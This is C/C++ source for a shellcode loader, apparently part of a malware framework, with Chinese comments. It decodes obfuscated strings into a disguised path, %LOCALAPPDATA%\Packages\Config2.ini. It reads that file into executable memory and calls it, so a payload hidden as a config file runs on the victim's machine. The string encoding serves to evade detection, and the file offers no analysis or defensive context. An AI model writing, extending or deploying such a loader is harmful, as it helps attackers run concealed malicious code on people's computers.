#include "../shellcode.h"
#include "Common.h"

typedef  void (WINAPI *InitEnv)(PSCENV pEnv);
SC_EXPORT_DATA(InitEnv, import_InitEnv)
SC_EXPORT_DATA(BYTE,debugflag)
//函数入口点

void decrypt(const int encrypted_data[], char* decrypted_output) {
	// 基础密钥，必须和加密时使用的密钥相同
	const int KEY = 23;

	int i = 0;
	while (encrypted_data[i] != 0) {
		// 解密算法: original_char = encrypted_val - base_key - index
		decrypted_output[i] = static_cast<char>(encrypted_data[i] - KEY - i);
		i++;
	}
	decrypted_output[i] = '\0'; // 添加字符串结束符
}
SC_EXPORT void first_ShellCodeOEP()
{
	SCENV env;
	import_InitEnv(&env);

	char appdata_path[MAX_PATH];
	env.m_pfnSHGetFolderPathA(NULL, 0x001c, NULL, 0, appdata_path);

	char decrypted_file[50];
	int encrypted_file[] = { 90, 135, 135, 128, 132, 131, 79, 76, 136, 142, 138, 0 };
	decrypt(encrypted_file, decrypted_file);
	char full_path[256]; // 确保足够大

	// 使用一个独立的索引 k 来构建 full_path，避免混淆
	int k = 0;
	// a. 复制基础 AppData 路径
	for (int i = 0; appdata_path[i] != '\0'; ++i) {
		full_path[k++] = appdata_path[i];
	}

	full_path[k++] = '\\'; // 添加路径分隔符
	//AppData\
	//
	//
	//Packages\
	//
	int Packages[] = { 103, 121, 124, 133, 124, 131, 130, 145, 123, 0 };

	char Packagesfile[50];
	decrypt(Packages, Packagesfile);
	for (int i = 0; Packagesfile[i] != '\0'; ++i) {
		full_path[k++] = Packagesfile[i];
	}

	for (int i = 0; decrypted_file[i] != '\0'; ++i) {
		full_path[k++] = decrypted_file[i];
	}
	full_path[k] = '\0';
	if (debugflag) {
		env.m_pfnMessageBoxA(0, full_path, 0, 0);
	}
	HANDLE hFile = NULL;
	DWORD fileSize = 0;
	LPVOID pShellcode = NULL;
	DWORD bytesRead = 0;
	hFile = env.m_pfnCreateFileA(full_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hFile == INVALID_HANDLE_VALUE) {
		return;
	}
	fileSize = env.m_pfnGetFileSize(hFile, NULL);
	if (fileSize == 0) {
		return;
	}
	pShellcode = env.m_pfnVirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!env.m_pfnReadFile(hFile, pShellcode, fileSize, &bytesRead, NULL)) {
		return;
	}

	void (*func)() = (void (*)())pShellcode;
	func();

	return;
}

